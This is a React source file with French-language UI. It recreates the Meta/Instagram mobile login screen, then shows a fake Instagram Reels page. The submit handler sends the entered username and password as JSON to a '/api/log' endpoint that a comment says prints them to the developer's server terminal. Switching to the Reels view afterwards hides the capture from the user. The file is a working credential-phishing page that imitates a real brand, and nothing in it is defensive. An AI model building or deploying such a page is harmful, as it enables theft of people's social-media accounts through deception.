import React, { useState } from 'react';
import instagramIcon from './assets/Instagram_icon.png';

const LoginScreen = ({ onLogin }) => {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');

  const handleSubmit = async (e) => {
    e.preventDefault();
    if (!email || !password) return;
    
    // Log local dans le navigateur
    console.log('Envoi au terminal...');
    
    // Envoi au terminal (serveur Vite)
    try {
      await fetch('/api/log', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ email, password }),
      }).catch(() => {});
    } catch (err) {
      console.error('Erreur d\'envoi au terminal:', err);
    }
    
    // Transition vers la vidéo (Instagram Reels)
    onLogin();
  };

  return (
    <div className="min-h-screen bg-[#1c1c1e] flex flex-col px-4 font-sans max-w-[500px] mx-auto sm:border-x sm:border-[#262626]">
      {/* Header Meta */}
      <div className="flex items-center justify-between pt-12 pb-8 relative">
        <button className="p-2 -ml-2 text-white">
          <svg className="w-6 h-6" fill="none" stroke="currentColor" strokeWidth={2.5} viewBox="0 0 24 24">
            <path strokeLinecap="round" strokeLinejoin="round" d="M15 19l-7-7 7-7" />
          </svg>
        </button>
        <div className="absolute left-1/2 -translate-x-1/2 flex items-center gap-1.5 font-semibold text-[17px] text-white">
          <svg viewBox="0 0 36 36" fill="currentColor" className="w-6 h-6">
            <path d="M25.7,13.8c-2.4,0-4.6,1.2-5.9,3.1c-1.3-1.9-3.5-3.1-5.9-3.1c-3.9,0-7.1,3.2-7.1,7.1s3.2,7.1,7.1,7.1c2.4,0,4.6-1.2,5.9-3.1c1.3,1.9,3.5,3.1,5.9,3.1c3.9,0,7.1-3.2,7.1-7.1S29.6,13.8,25.7,13.8z M13.8,25.3c-2.4,0-4.4-2-4.4-4.4s2-4.4,4.4-4.4s4.4,2,4.4,4.4S16.2,25.3,13.8,25.3z M25.7,25.3c-2.4,0-4.4-2-4.4-4.4s2-4.4,4.4-4.4s4.4,2,4.4,4.4S28.1,25.3,25.7,25.3z" />
          </svg>
          Meta
        </div>
        <div className="w-6" />
      </div>

      <div className="flex-1 flex flex-col mt-4">
        {/* Logo Instagram */}
        <div className="flex justify-center mb-8">
          <img src={instagramIcon} alt="Instagram" className="w-16 h-16 rounded-[14px] shadow-sm" />
        </div>

        {/* Formulaire */}
        <form className="w-full flex flex-col gap-4" onSubmit={handleSubmit}>
          
          {/* Input Email/Username */}
          <div className="relative border border-[#444] rounded-2xl bg-transparent px-4 py-2 flex flex-col justify-center min-h-[64px]">
             {email && (
               <span className="text-[#a8a8a8] text-[13px] leading-tight mb-1">Nom de profil, e-mail ou numéro de mobile</span>
             )}
             <input
              type="text"
              placeholder={email ? "" : "Nom de profil, e-mail ou numéro de mobile"}
              className="w-full bg-transparent text-white text-[15px] focus:outline-none placeholder-[#a8a8a8] p-0"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
            />
          </div>

          {/* Input Password */}
          <div className="relative border border-[#444] rounded-2xl bg-transparent px-4 py-2 flex flex-col justify-center min-h-[64px]">
            {password && (
               <span className="text-[#a8a8a8] text-[13px] leading-tight mb-1">Mot de passe</span>
            )}
            <input
              type="password"
              placeholder={password ? "" : "Mot de passe"}
              className="w-full bg-transparent text-white text-[15px] focus:outline-none placeholder-[#a8a8a8] p-0"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
            />
          </div>

          <button
            type="submit"
            className="mt-2 w-full bg-[#0064e0] text-white py-3.5 rounded-full font-semibold text-[15px] hover:bg-[#0055c4] transition duration-200"
          >
            Se connecter
          </button>
        </form>

        {/* Mot de passe oublié */}
        <div className="w-full text-center mt-6">
          <a href="#" className="text-white text-[15px] font-semibold hover:opacity-70 transition-opacity">
            Mot de passe oublié ?
          </a>
        </div>
      </div>

      {/* Footer / Créer un compte */}
      <div className="w-full pb-8 pt-4 mt-auto">
        <button className="w-full border border-[#4791ff] text-[#4791ff] py-3.5 rounded-full text-[15px] font-semibold bg-transparent transition-colors hover:bg-white/5">
          Créer un nouveau compte
        </button>
      </div>
    </div>
  );
};

const ReelsScreen = () => {
  return (
    <div className="h-screen w-full bg-black relative flex flex-col overflow-hidden max-w-[500px] mx-auto sm:border-x sm:border-[#262626]">
      {/* En-tête Reels */}
      <div className="absolute top-0 w-full p-4 flex justify-between items-center z-10 bg-gradient-to-b from-black/60 to-transparent">
        <h1 className="text-white text-2xl font-bold">Reels</h1>
        <div className="flex gap-4">
          <svg className="w-7 h-7 text-white" fill="none" stroke="currentColor" viewBox="0 0 24 24">
            <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M3 9a2 2 0 012-2h.93a2 2 0 001.664-.89l.812-1.22A2 2 0 0110.07 4h3.86a2 2 0 011.664.89l.812 1.22A2 2 0 0018.07 7H19a2 2 0 012 2v9a2 2 0 01-2 2H5a2 2 0 01-2-2V9z" />
            <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M15 13a3 3 0 11-6 0 3 3 0 016 0z" />
          </svg>
        </div>
      </div>

      {/* Conteneur Vidéo */}
      <div className="flex-1 relative bg-[#121212]">
        <video 
          className="w-full h-full object-cover"
          autoPlay 
          loop 
          muted 
          playsInline
          src="http://commondatastorage.googleapis.com/gtv-videos-bucket/sample/ForBiggerFun.mp4"
        />
        
        {/* Actions sur le côté droit */}
        <div className="absolute right-4 bottom-24 flex flex-col items-center gap-6 z-10 drop-shadow-md">
          <div className="flex flex-col items-center gap-1 cursor-pointer">
            <svg className="w-8 h-8 text-white hover:text-red-500 transition-colors" fill="none" stroke="currentColor" viewBox="0 0 24 24">
              <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M4.318 6.318a4.5 4.5 0 000 6.364L12 20.364l7.682-7.682a4.5 4.5 0 00-6.364-6.364L12 7.636l-1.318-1.318a4.5 4.5 0 00-6.364 0z" />
            </svg>
            <span className="text-white text-xs font-semibold">124 K</span>
          </div>
          <div className="flex flex-col items-center gap-1 cursor-pointer">
            <svg className="w-8 h-8 text-white" fill="none" stroke="currentColor" viewBox="0 0 24 24">
              <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M8 12h.01M12 12h.01M16 12h.01M21 12c0 4.418-4.03 8-9 8a9.863 9.863 0 01-4.255-.949L3 20l1.395-3.72C3.512 15.042 3 13.574 3 12c0-4.418 4.03-8 9-8s9 3.582 9 8z" />
            </svg>
            <span className="text-white text-xs font-semibold">453</span>
          </div>
          <div className="flex flex-col items-center gap-1 cursor-pointer">
            <svg className="w-8 h-8 text-white" fill="none" stroke="currentColor" viewBox="0 0 24 24">
              <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M12 19l9 2-9-18-9 18 9-2zm0 0v-8" />
            </svg>
            <span className="text-white text-xs font-semibold">12 K</span>
          </div>
          <div className="flex flex-col items-center gap-1 cursor-pointer">
            <svg className="w-8 h-8 text-white" fill="none" stroke="currentColor" viewBox="0 0 24 24">
              <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M12 5v.01M12 12v.01M12 19v.01M12 6a1 1 0 110-2 1 1 0 010 2zm0 7a1 1 0 110-2 1 1 0 010 2zm0 7a1 1 0 110-2 1 1 0 010 2z" />
            </svg>
          </div>
          <div className="w-9 h-9 rounded-md border-2 border-white overflow-hidden mt-2 cursor-pointer">
            <img src="https://images.unsplash.com/photo-1534528741775-53994a69daeb?auto=format&fit=crop&w=64&h=64" alt="Audio" className="w-full h-full object-cover animate-[spin_4s_linear_infinite]" />
          </div>
        </div>

        {/* Informations en bas */}
        <div className="absolute left-4 bottom-20 right-16 z-10 drop-shadow-md">
          <div className="flex items-center gap-3 mb-3">
            <img src="https://images.unsplash.com/photo-1534528741775-53994a69daeb?auto=format&fit=crop&w=32&h=32" alt="User" className="w-9 h-9 rounded-full border border-gray-500" />
            <span className="text-white font-semibold text-[15px]">nature_lover</span>
            <button className="border border-white text-white text-xs px-3 py-1.5 rounded-lg ml-1 font-semibold hover:bg-white hover:text-black transition-colors">
              Suivre
            </button>
          </div>
          <p className="text-white text-sm line-clamp-2 mb-2">
            Exploring the beautiful mountains today! 🏔️✨ #nature #mountains #adventure #explore
          </p>
          <div className="flex items-center gap-2 mt-2 bg-white/20 w-max px-2 py-1 rounded-full backdrop-blur-sm">
            <svg className="w-3.5 h-3.5 text-white" fill="currentColor" viewBox="0 0 24 24">
              <path d="M12 2C6.477 2 2 6.477 2 12s4.477 10 10 10 10-4.477 10-10S17.523 2 12 2zm0 14.5c-2.481 0-4.5-2.019-4.5-4.5S9.519 7.5 12 7.5s4.5 2.019 4.5 4.5-2.019 4.5-4.5 4.5z"/>
            </svg>
            <span className="text-white text-xs font-medium truncate max-w-[150px]">Audio original - nature_lover</span>
          </div>
        </div>
      </div>

      {/* Barre de navigation inférieure */}
      <div className="h-12 bg-black border-t border-[#262626] flex justify-around items-center px-2 pb-safe">
        <svg className="w-6 h-6 text-white" fill="none" stroke="currentColor" viewBox="0 0 24 24">
          <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M3 12l2-2m0 0l7-7 7 7M5 10v10a1 1 0 001 1h3m10-11l2 2m-2-2v10a1 1 0 01-1 1h-3m-6 0a1 1 0 001-1v-4a1 1 0 011-1h2a1 1 0 011 1v4a1 1 0 001 1m-6 0h6" />
        </svg>
        <svg className="w-6 h-6 text-white" fill="none" stroke="currentColor" viewBox="0 0 24 24">
          <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M21 21l-6-6m2-5a7 7 0 11-14 0 7 7 0 0114 0z" />
        </svg>
        <svg className="w-6 h-6 text-white" fill="none" stroke="currentColor" viewBox="0 0 24 24">
          <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M12 4v16m8-8H4" />
        </svg>
        {/* Icône Reels active */}
        <div className="relative">
          <svg className="w-6 h-6 text-white" fill="currentColor" viewBox="0 0 24 24">
            <path d="M17.5 2h-11C4.019 2 2 4.019 2 6.5v11C2 19.981 4.019 22 6.5 22h11c2.481 0 4.5-2.019 4.5-4.5v-11C22 4.019 19.981 2 17.5 2zM12 17.5c-3.033 0-5.5-2.467-5.5-5.5S8.967 6.5 12 6.5s5.5 2.467 5.5 5.5-2.467 5.5-5.5 5.5z"/>
          </svg>
          <div className="absolute -bottom-2 left-1/2 -translate-x-1/2 w-1 h-1 bg-red-500 rounded-full"></div>
        </div>
        <div className="w-7 h-7 rounded-full overflow-hidden border-2 border-white">
          <img src="https://images.unsplash.com/photo-1534528741775-53994a69daeb?auto=format&fit=crop&w=32&h=32" alt="Profile" className="w-full h-full object-cover" />
        </div>
      </div>
    </div>
  );
};

const App = () => {
  const [isLoggedIn, setIsLoggedIn] = useState(false);

  return isLoggedIn ? (
    <ReelsScreen />
  ) : (
    <LoginScreen onLogin={() => setIsLoggedIn(true)} />
  );
};

export default App;